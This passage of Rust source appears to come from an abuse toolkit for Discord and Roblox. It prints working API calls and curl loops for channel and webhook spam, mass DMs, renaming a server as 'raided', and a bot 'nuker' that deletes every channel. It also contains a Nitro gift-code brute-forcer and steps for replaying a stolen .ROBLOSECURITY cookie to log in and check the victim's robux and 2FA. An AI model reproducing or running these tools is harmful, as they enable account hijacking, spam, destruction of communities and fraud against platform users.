    spec(out, "POST", "https://discord.com/api/v10/channels/<channel_id>/messages", token, Some(&format!(r#"{{"content":"{msg}"}}"#)));
    spec(out, "PATCH", &format!("https://discord.com/api/v10/guilds/{guild}"), token, Some(r#"{"name":"raided by ithildin"}"#));
    out.blank();
    out.text("create first, then post into the ids it returns.");
}

fn t_spam(arg: &str, out: &Output) {
    out.heading("channel spammer");
    let mut it = arg.splitn(3, ' ');
    let token = it.next().unwrap_or("<token>");
    let channel = it.next().unwrap_or("<channel_id>");
    let msg = it.next().unwrap_or("spam");
    out.field("body", format!(r#"{{"content":"{msg}"}}"#));
    spec(out, "POST", &format!("https://discord.com/api/v10/channels/{channel}/messages"), token, Some(&format!(r#"{{"content":"{msg}"}}"#)));
    out.blank();
    out.text("shell loop:");
    out.text(format!("for i in $(seq 1 20); do curl -s -X POST 'https://discord.com/api/v10/channels/{channel}/messages' -H 'Authorization: {token}' -H 'Content-Type: application/json' -d '{{\"content\":\"{msg} {{{{i}}}}\"}}'; sleep 1; done"));
}

fn t_delfriends(arg: &str, out: &Output) {
    out.heading("delete friends");
    let token = arg.split_whitespace().next().unwrap_or("<token>");
    spec(out, "GET", "https://discord.com/api/v10/users/@me/relationships", token, None);
    spec(out, "DELETE", "https://discord.com/api/v10/users/@me/relationships/<user_id>", token, None);
    out.blank();
    out.text("type 1 in the relationship list is a friend, type 2 a pending request.");
}

fn t_blockfriends(arg: &str, out: &Output) {
    out.heading("block friends");
    let token = arg.split_whitespace().next().unwrap_or("<token>");
    spec(out, "PUT", "https://discord.com/api/v10/users/@me/relationships/<user_id>", token, Some(r#"{"type":2}"#));
    out.blank();
    out.text("type 2 = blocked. type 1 = friend, 3 = incoming, 4 = outgoing.");
}

fn t_massdm(arg: &str, out: &Output) {
    out.heading("mass dm");
    let mut it = arg.splitn(2, ' ');
    let token = it.next().unwrap_or("<token>");
    let msg = it.next().unwrap_or("hello");
    spec(out, "GET", "https://discord.com/api/v10/users/@me/channels", token, None);
    spec(out, "POST", "https://discord.com/api/v10/channels/<dm_channel_id>/messages", token, Some(&format!(r#"{{"content":"{msg}"}}"#)));
    out.blank();
    out.text("open the dm channel first (POST /users/@me/channels with recipient_id),");
    out.text("then post. unverified accounts are capped at roughly 5 dms a minute.");
}

fn t_deldm(arg: &str, out: &Output) {
    out.heading("delete dms");
    let token = arg.split_whitespace().next().unwrap_or("<token>");
    spec(out, "GET", "https://discord.com/api/v10/users/@me/channels", token, None);
    spec(out, "DELETE", "https://discord.com/api/v10/channels/<channel_id>", token, None);
    out.blank();
    out.text("this hides the dm from your sidebar only, the other side keeps it.");
}

fn t_status(arg: &str, out: &Output) {
    out.heading("status changer");
    let mut it = arg.splitn(2, ' ');
    let token = it.next().unwrap_or("<token>");
    let text = it.next().unwrap_or("ithildin");
    spec(
        out,
        "PATCH",
        "https://discord.com/api/v10/users/@me/settings",
        token,
        Some(&format!(r#"{{"custom_status":{{"text":"{text}"}}}}"#)),
    );
    out.blank();
    out.text("add \"emoji_id\" next to text for an emoji.");
}

fn t_lang(arg: &str, out: &Output) {
    out.heading("language changer");
    let mut it = arg.split_whitespace();
    let token = it.next().unwrap_or("<token>");
    let locale = it.next().unwrap_or("en-GB");
    spec(
        out,
        "PATCH",
        "https://discord.com/api/v10/users/@me/settings",
        token,
        Some(&format!(r#"{{"locale":"{locale}"}}"#)),
    );
    out.blank();
    out.text("common values: en-US en-GB de fr es-ES ja pt-BR ru tr");
}

fn t_house(arg: &str, out: &Output) {
    out.heading("house changer");
    let mut it = arg.split_whitespace();
    let token = it.next().unwrap_or("<token>");
    let guild = it.next().unwrap_or("<guild_id>");
    out.text("join the server the account should live in, then:");
    spec(
        out,
        "PATCH",
        &format!("https://discord.com/api/v10/users/@me/guilds/{guild}/settings"),
        token,
        Some(r#"{"channel_overrides":{}}"#),
    );
    out.blank();
    out.text("the hq badge needs the account to be in the developer server, not this call.");
}

fn t_theme(arg: &str, out: &Output) {
    out.heading("theme changer");
    let token = arg.split_whitespace().next().unwrap_or("<token>");
    spec(out, "PATCH", "https://discord.com/api/v10/users/@me/settings", token, Some(r#"{"theme":"dark"}"#));
    spec(out, "PATCH", "https://discord.com/api/v10/users/@me/settings", token, Some(r#"{"theme":"light"}"#));
    out.blank();
    out.text("values are exactly dark or light, anything else is rejected.");
}

// ---------------------------------------------------------------- discord: bot / webhook / misc

fn b_nuker(arg: &str, out: &Output) {
    out.heading("bot server nuker");
    let mut it = arg.split_whitespace();
    let token = it.next().unwrap_or("<bot token>");
    let guild = it.next().unwrap_or("<guild_id>");
    out.text("bot must be in the guild with administrator.");
    spec(out, "GET", &format!("https://discord.com/api/v10/guilds/{guild}/channels"), &format!("Bot {token}"), None);
    spec(out, "DELETE", "https://discord.com/api/v10/channels/<channel_id>", &format!("Bot {token}"), None);
    spec(out, "POST", &format!("https://discord.com/api/v10/guilds/{guild}/channels"), &format!("Bot {token}"), Some(r#"{"name":"nuked","type":0}"#));
    out.blank();
    out.text("bots bypass the per-account rate limits but not the per-guild ones.");
}

async fn invite_info(code: &str, _out: &Output) -> Result<Json, String> {
    let json = http_json(&format!(
        "https://discord.com/api/v10/invites/{code}?with_counts=true"
    ))
    .await?;
    if json["code"].as_str().is_none() && json["guild"]["id"].as_str().is_none() {
        let why = json["message"].as_str().unwrap_or("unknown");
        return Err(format!("discord rejected that invite: {why}"));
    }
    Ok(json)
}

async fn b_invite(arg: &str, out: &Output) -> RunResult {
    let code = arg.trim();
    if code.is_empty() {
        return Err("enter an invite code, e.g. aBcDeF".into());
    }
    out.heading("invite to id");
    out.progress("resolving invite");
    let json = invite_info(code, out).await?;
    out.field("guild id", json["guild"]["id"].as_str().unwrap_or("?"));
    out.field("guild", json["guild"]["name"].as_str().unwrap_or("?"));
    out.field("channel", json["channel"]["name"].as_str().unwrap_or("?"));
    out.field("members", json["approximate_member_count"].as_u64().unwrap_or(0).to_string());
    Ok(())
}

async fn server_info(arg: &str, out: &Output) -> RunResult {
    let code = arg.trim();
    if code.is_empty() {
        return Err("enter an invite code, e.g. aBcDeF".into());
    }
    out.heading("server info");
    out.progress("resolving invite");
    let json = invite_info(code, out).await?;

    let g = &json["guild"];
    out.field("name", g["name"].as_str().unwrap_or("?"));
    out.field("id", g["id"].as_str().unwrap_or("?"));
    if let Some(d) = g["description"].as_str() {
        if !d.is_empty() {
            out.field("description", d.chars().take(200).collect::<String>());
        }
    }
    out.field("members", json["approximate_member_count"].as_u64().unwrap_or(0).to_string());
    out.field("online", json["approximate_presence_count"].as_u64().unwrap_or(0).to_string());
    out.field("verification", g["verification_level"].as_u64().unwrap_or(0).to_string());
    out.field("boosts", g["premium_subscription_count"].as_u64().unwrap_or(0).to_string());
    if let Some(icon) = g["icon"].as_str() {
        out.field("icon", format!("https://cdn.discordapp.com/icons/{}/{icon}.png", g["id"].as_str().unwrap_or("")));
    }
    if let Some(banner) = g["banner"].as_str() {
        out.field("banner", format!("https://cdn.discordapp.com/banners/{}/{banner}.png", g["id"].as_str().unwrap_or("")));
    }
    if let Some(features) = g["features"].as_array() {
        let list: Vec<&str> = features.iter().filter_map(|f| f.as_str()).take(12).collect();
        if !list.is_empty() {
            out.field("features", list.join(", "));
        }
    }
    Ok(())
}

fn webhook_parts(url: &str) -> Result<(String, String), String> {
    let trimmed = url.trim().trim_end_matches('/');
    let tail = trimmed
        .rsplit('/')
        .take(2)
        .collect::<Vec<&str>>();
    if tail.len() < 2 {
        return Err("expected .../webhooks/<id>/<token>".into());
    }
    let token = tail.first().copied().unwrap_or("").to_string();
    let id = tail.get(1).copied().unwrap_or("").to_string();
    if id.is_empty() || token.is_empty() || !id.chars().all(|c| c.is_ascii_digit()) {
        return Err("expected .../webhooks/<numeric id>/<token>".into());
    }
    Ok((id, token))
}

async fn w_info(arg: &str, out: &Output) -> RunResult {
    let (id, token) = webhook_parts(arg)?;
    out.heading("webhook info");
    out.progress("asking discord");
    let json = http_json(&format!("https://discord.com/api/webhooks/{id}/{token}")).await?;
    if json["message"].as_str().is_some() && json["id"].as_str().is_none() {
        return Err(format!("discord says: {}", json["message"].as_str().unwrap_or("unknown")));
    }
    out.field("name", json["name"].as_str().unwrap_or("?"));
    out.field("id", json["id"].as_str().unwrap_or(&id));
    out.field("channel", json["channel_id"].as_str().unwrap_or("?"));
    out.field("guild", json["guild_id"].as_str().unwrap_or("(dm webhook)"));
    out.field("application", json["application_id"].as_str().unwrap_or("(none)"));
    if let Some(a) = json["avatar"].as_str() {
        out.field("avatar", format!("https://cdn.discordapp.com/avatars/{id}/{a}.png"));
    }
    Ok(())
}

fn w_delete(arg: &str, out: &Output) {
    out.heading("webhook delete");
    match webhook_parts(arg) {
        Ok((id, token)) => {
            spec(out, "DELETE", &format!("https://discord.com/api/webhooks/{id}/{token}"), "", None);
            out.blank();
            out.text("no auth header, the token in the url is the credential.");
        }
        Err(e) => out.warn(e),
    }
}

fn w_spam(arg: &str, out: &Output) {
    out.heading("webhook spammer (shit lowk suck a bit but i fixed from og)");
    let mut it = arg.splitn(2, ' ');
    let url = it.next().unwrap_or("").to_string();
    let msg = it.next().unwrap_or("spam").to_string();
    match webhook_parts(&url) {
        Ok((id, token)) => {
            let target = format!("https://discord.com/api/webhooks/{id}/{token}");
            spec(out, "POST", &target, "", Some(&format!(r#"{{"content":"{msg}"}}"#)));
            out.blank();
            out.text("shell loop:");
            out.text(format!(
    "for i in $(seq 1 30); do echo \"Sending message $i/30\"; curl -s -o /dev/null -w \"HTTP %{{http_code}}\\n\" -H 'Content-Type: application/json' -d \"{{\\\"content\\\":\\\"{msg}\\\"}}\" \"{target}\"; sleep 2; done"));
            out.blank();
            out.text("webhooks allow about 30 posts per minute before 429. which is why sleep 2 cuh");
        }
        Err(e) => out.warn(e),
    }
}

fn w_gen(out: &Output) {
    let mut rng = Rng::seeded();
    let chars: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_-";
    out.heading("webhook generator");
    for _ in 0..3 {
        let mut id = String::new();
        for _ in 0..18 {
            id.push(rng.pick(b"0123456789"));
        }
        let mut token = String::new();
        for _ in 0..68 {
            token.push(rng.pick(chars));
        }
        out.text(format!("https://discord.com/api/webhooks/{id}/{token}"));
    }
    out.blank();
    out.text("shaped correctly but unregistered, nothing will answer.");
}

async fn nitro(arg: &str, out: &Output) -> RunResult {
    let count: usize = arg.trim().parse().unwrap_or(5).clamp(1, 25);
    let mut rng = Rng::seeded();
    let chars: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    out.heading(format!("testing {count} gift codes"));
    let mut valid = 0usize;
    for i in 0..count {
        let mut code = String::new();
        for _ in 0..16 {
            code.push(rng.pick(chars));
        }
        out.progress(format!("{}/{}", i + 1, count));
        match http_json(&format!(
            "https://discord.com/api/v10/entitlements/gift-codes/{code}"
        ))
        .await
        {
            Ok(j) => {
                valid += 1;
                out.field("hit", format!("discord.gift/{code}"));
                if let Some(plan) = j["subscription_plan"]["name"].as_str() {
                    out.field("plan", plan);
                }
            }
            Err(_) => {}
        }
        tokio::time::sleep(Duration::from_millis(400)).await;
    }
    out.blank();
    out.field("hits", format!("{valid} / {count}"));
    out.text("16 chars is the current length. odds are brutal, run a lot.");
    Ok(())
}

// ---------------------------------------------------------------- roblox

async fn roblox_id(username: &str, out: &Output) -> Result<u64, String> {
    out.progress("resolving username");
    let json = http_json(&format!(
        "https://users.roblox.com/v1/users/search?keyword={}&limit=10",
        url_encode(username)
    ))
    .await?;
    let list = json["data"].as_array().ok_or("roblox returned no list")?;
    let mut fallback: Option<u64> = None;
    for entry in list.iter() {
        let id = entry["id"].as_u64().unwrap_or(0);
        if id == 0 {
            continue;
        }
        if fallback.is_none() {
            fallback = Some(id);
        }
        if entry["name"].as_str().unwrap_or("").eq_ignore_ascii_case(username) {
            return Ok(id);
        }
    }
    fallback.ok_or_else(|| format!("no roblox user called {username}"))
}

async fn roblox_profile(id: u64, out: &Output) -> RunResult {
    out.progress("fetching profile");
    let json = http_json(&format!("https://users.roblox.com/v1/users/{id}")).await?;
    if json["errors"].as_array().is_some() && json["id"].as_u64().is_none() {
        return Err(format!("roblox has no user {id}"));
    }

    out.field("username", json["name"].as_str().unwrap_or("?"));
    out.field("display", json["displayName"].as_str().unwrap_or("?"));
    out.field("id", id.to_string());
    out.field("created", json["created"].as_str().unwrap_or("?"));
    out.field("verified", json["hasVerifiedBadge"].as_bool().unwrap_or(false).to_string());
    out.field("banned", json["isBanned"].as_bool().unwrap_or(false).to_string());
    if let Some(d) = json["description"].as_str() {
        if !d.is_empty() {
            out.field("about", d.chars().take(300).collect::<String>());
        }
    }

    if let Ok(j) = http_json(&format!("https://friends.roblox.com/v1/users/{id}/followers/count")).await {
        out.field("followers", j["count"].as_u64().unwrap_or(0).to_string());
    }
    if let Ok(j) = http_json(&format!("https://friends.roblox.com/v1/users/{id}/followings/count")).await {
        out.field("following", j["count"].as_u64().unwrap_or(0).to_string());
    }
    if let Ok(j) = http_json(&format!(
        "https://thumbnails.roblox.com/v1/users/avatar?userIds={id}&size=420x420&format=Png&isCircular=false"
    ))
    .await
    {
        if let Some(url) = j["data"].as_array().and_then(|a| a.first()).and_then(|d| d["imageUrl"].as_str()) {
            out.field("avatar", url);
        }
    }
    out.field("profile", format!("https://www.roblox.com/users/{id}/profile"));
    Ok(())
}

async fn r_user(arg: &str, out: &Output) -> RunResult {
    let user = arg.trim();
    if !valid_handle(user) {
        return Err("enter a roblox username".into());
    }
    out.heading(format!("roblox user: {user}"));
    let id = roblox_id(user, out).await?;
    roblox_profile(id, out).await
}

async fn r_id(arg: &str, out: &Output) -> RunResult {
    let id: u64 = arg
        .trim()
        .parse()
        .map_err(|_| "enter a numeric roblox user id".to_string())?;
    out.heading(format!("roblox id: {id}"));
    roblox_profile(id, out).await
}

fn r_cookie(arg: &str, out: &Output) -> RunResult {
    let cookie = arg.trim();
    if cookie.len() < 100 {
        return Err("that is too short for a .ROBLOSECURITY value".into());
    }
    out.heading("roblox cookie");
    out.field("length", cookie.len().to_string());
    out.field("warning header", cookie.starts_with("_|WARNING").to_string());
    out.blank();
    out.text("the cookie is opaque, so it has to be replayed to prove anything.");
    spec(
        out,
        "GET",
        "https://users.roblox.com/v1/users/authenticated",
        "",
        None,
    );
    out.field("cookie header", format!(".ROBLOSECURITY={}", cookie.chars().take(40).collect::<String>() + "..."));
    out.blank();
    out.text("worth checking: robux balance, premium, and whether 2fa is on.");
    spec(out, "GET", "https://economy.roblox.com/v1/user/currency", "", None);
    Ok(())
}

fn r_login(arg: &str, out: &Output) -> RunResult {
    let cookie = arg.trim();
    if cookie.is_empty() {
        return Err("paste the .ROBLOSECURITY value".into());
    }
    out.heading("roblox cookie login");
    out.text("1. clear roblox.com cookies in the browser");
    out.text("2. open devtools, application, cookies, add:");
    out.field("name", ".ROBLOSECURITY");
    out.field("value", format!("{}...", cookie.chars().take(40).collect::<String>()));
    out.field("domain", ".roblox.com");
    out.text("3. reload roblox.com, you land signed in");
    out.blank();
    out.text("or replay the auth endpoint, it also needs x-csrf-token:");
    spec(out, "POST", "https://auth.roblox.com/v2/logout", "", None);
    out.blank();
    out.text("the first POST returns 403 with an x-csrf-token header, send it back.");
    Ok(())
}
